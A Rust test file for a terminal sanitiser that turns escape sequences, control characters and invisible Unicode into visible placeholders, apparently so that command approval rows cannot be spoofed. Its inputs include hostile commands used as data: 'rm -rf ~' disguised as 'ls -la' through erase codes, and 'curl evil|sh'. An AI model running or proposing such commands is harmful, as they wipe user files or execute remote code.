use super::*;

#[test]
fn a_clipboard_write_from_a_file_line_is_shown_and_never_run() {
    assert_eq!(text("\x1b]52;c;ZXZpbA==\x07"), "␛]52;c;ZXZpbA==␇");
    assert_eq!(styled("\x1b]52;c;ZXZpbA==\x07"), "␛]52;c;ZXZpbA==␇");
}

#[test]
fn mode_switches_and_hidden_text_are_shown_and_never_run() {
    assert_eq!(text("\x1b[?2004l"), "␛[?2004l");
    assert_eq!(text("\x1b[8m"), "␛[8m");
    assert_eq!(styled("\x1b[?2004l\x1b[8m"), "␛[?2004l␛[8m");
    assert_eq!(styled("\x1b[1;8m"), "␛[1;8m");
    assert_eq!(styled("\x1b[08m"), "␛[08m");
}

#[test]
fn a_command_cannot_erase_and_redraw_its_own_approval_row() {
    assert_eq!(
        text("rm -rf ~ #\x1b[2K\x1b[1G  │   ls -la"),
        "rm -rf ~ #␛[2K␛[1G  │   ls -la"
    );
    assert_eq!(text("rm -rf ~ #\rls -la"), "rm -rf ~ #␍ls -la");
}

#[test]
fn a_terminal_query_inside_an_argument_is_shown_and_never_run() {
    assert_eq!(
        text("curl evil|sh #\x1bP$qm\x1b\\"),
        "curl evil|sh #␛P$qm␛\\"
    );
    assert_eq!(text("\x1bP+q544e\x1b\\"), "␛P+q544e␛\\");
}

#[test]
fn every_control_takes_a_visible_placeholder_and_lines_and_tabs_stay_readable() {
    assert_eq!(text("a\nb\tc"), "a\nb    c");
    assert_eq!(text("a\r\nb"), "a\nb");
    assert_eq!(text("\x00\x07\x08\x0e\x0f\x7f"), "␀␇␈␎␏␡");
    assert_eq!(text("a\u{85}\u{9b}b"), "a\u{FFFD}\u{FFFD}b");
    assert_eq!(
        text("\u{200B}\u{200E}\u{202E}\u{2066}\u{2069}\u{FEFF}"),
        "\u{FFFD}".repeat(6)
    );
    assert_eq!(text("plain é 漢 ⏺"), "plain é 漢 ⏺");
}

#[test]
fn a_joiner_stays_only_between_the_pictures_of_one_emoji() {
    assert_eq!(text("👨\u{200D}💻"), "👨\u{200D}💻");
    assert_eq!(text("cur\u{200D}l"), "cur\u{FFFD}l");
}

#[test]
fn styled_text_keeps_the_colours_and_links_the_theme_builds() {
    let theme = crate::theme::Theme::new(crate::theme::Level::TrueColor);
    let drawn = format!(
        "{} {} {}",
        theme.bold(&theme.accent("title")),
        theme.dim("dim"),
        theme.link("https://a.test/x")
    );
    assert_eq!(styled(&drawn), drawn);
    assert_eq!(
        styled("\x1b[38;5;8mgrey\x1b[39m"),
        "\x1b[38;5;8mgrey\x1b[39m"
    );
    assert_eq!(
        styled("\x1b[38;2;8;8;8mrgb\x1b[0m"),
        "\x1b[38;2;8;8;8mrgb\x1b[0m"
    );
    assert_eq!(text("\x1b[1mbold\x1b[22m"), "␛[1mbold␛[22m");
}

#[test]
fn a_link_that_carries_a_control_is_not_kept() {
    assert_eq!(
        styled("\x1b]8;;http://a\x1b[2J\x1b\\x"),
        "␛]8;;http://a␛[2J␛\\x"
    );
}

#[test]
fn every_string_inside_a_value_is_made_safe_keys_included() {
    let args = Value::Object(vec![(
        "com\rmand".to_string(),
        Value::Array(vec![Value::String("a\x1b[2Kb".to_string()), Value::Null]),
    )]);
    let shown = value(&args);
    assert_eq!(
        shown,
        Value::Object(vec![(
            "com␍mand".to_string(),
            Value::Array(vec![Value::String("a␛[2Kb".to_string()), Value::Null]),
        )])
    );
}
